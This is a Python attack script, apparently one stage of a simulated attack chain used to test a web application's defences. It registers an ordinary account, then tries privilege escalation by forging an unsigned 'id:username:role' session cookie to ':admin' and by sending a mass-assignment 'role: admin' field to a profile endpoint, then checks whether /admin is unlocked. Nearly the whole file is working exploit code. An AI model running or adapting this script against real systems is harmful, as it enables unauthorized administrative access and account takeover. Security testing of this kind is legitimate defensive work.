#!/usr/bin/env python3
"""
Attack Stage 3: Privilege Escalation via Cookie Forgery & Mass Assignment (MITRE T1068)
=======================================================================================
1. Discovers signup page, registers an ordinary customer with a random password.
2. Inspects the issued session cookie format (`id:username:role`) and replays forged `:admin` cookie.
3. Also tests mass-assignment `{"role": "admin"}` against `/api/user/profile`.
"""

import argparse
from html.parser import HTMLParser
import random
import secrets
import time
from urllib.parse import urljoin

import httpx


class SignupFormParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.action = "/api/auth/register"

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        if tag == "form":
            attr_map = dict(attrs)
            if attr_map.get("action"):
                self.action = attr_map["action"] or "/api/auth/register"


def run_priv_esc(target: str, delay: float = 1.5) -> None:
    target = target.rstrip("/")
    username = f"ext_user_{random.randint(1000, 9999)}"
    password = f"Ext{secrets.token_urlsafe(10)}!9"

    print("\n" + "=" * 65)
    print(" ATTACK STAGE 3 // PRIVILEGE ESCALATION (COOKIE FORGERY + MASS ASSIGNMENT)")
    print(f" Target: {target}")
    print("=" * 65 + "\n")

    with httpx.Client(timeout=18.0, follow_redirects=False) as client:
        reg_url = f"{target}/api/auth/register"
        try:
            reg_page = client.get(f"{target}/register")
            if reg_page.status_code == 200:
                fp = SignupFormParser()
                fp.feed(reg_page.text)
                reg_url = urljoin(target + "/", fp.action or "/api/auth/register")
        except httpx.RequestError:
            pass

        time.sleep(delay)
        reg = client.post(
            reg_url,
            json={"username": username, "password": password, "full_name": "External Tester"},
            headers={"Accept": "application/json"},
        )
        if reg.status_code not in (200, 201):
            print(f" [!] Customer registration blocked or rejected: HTTP {reg.status_code} ({reg.text[:140]})")
            return

        cookies = dict(client.cookies)
        print(f"[*] Registered fresh customer '{username}'. Issued cookies: {cookies}")
        time.sleep(delay)

        base_admin = client.get(f"{target}/admin", headers={"Accept": "application/json"})
        print(f"[*] Baseline /admin check as customer -> HTTP {base_admin.status_code}")
        time.sleep(delay)

        # Probe 1: Insecure unsigned cookie forgery
        for cookie_name, cookie_val in list(cookies.items()):
            if ":customer" in cookie_val:
                forged = cookie_val.rsplit(":", 1)[0] + ":admin"
                print(f"[!] Detected insecure unsigned cookie! Forging '{cookie_val}' -> '{forged}'")
                client.cookies.set(cookie_name, forged)
                break

        time.sleep(delay)
        forged_check = client.get(f"{target}/admin", headers={"Accept": "application/json"})
        print(f"[*] Forged /admin check -> HTTP {forged_check.status_code}")

        # Probe 2: Mass-assignment role elevation
        time.sleep(delay)
        profile_res = client.post(
            f"{target}/api/user/profile",
            json={"full_name": "External Tester", "role": "admin"},
            headers={"Accept": "application/json"},
        )
        print(f"[*] Mass-assignment probe on {target}/api/user/profile -> HTTP {profile_res.status_code}")

        time.sleep(delay)
        admin_check = client.get(f"{target}/admin", headers={"Accept": "application/json"})
        if admin_check.status_code == 200:
            print(" [SUCCESS] Unauthorized admin portal unlocked (/admin returned HTTP 200)!")
        elif admin_check.status_code == 429:
            print(" [HELD] Admin escalation placed under CyberDefense Temporary Hold (HTTP 429).")
        else:
            print(f" [BLOCKED] Admin endpoint access denied/contained (HTTP {admin_check.status_code}).")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Black-box privilege escalation exploit")
    parser.add_argument("--target", default="http://127.0.0.1:5000", help="Target HTTP URL")
    parser.add_argument("--delay", type=float, default=1.5, help="Delay between attack steps (seconds)")
    args = parser.parse_args()
    run_priv_esc(args.target, delay=args.delay)
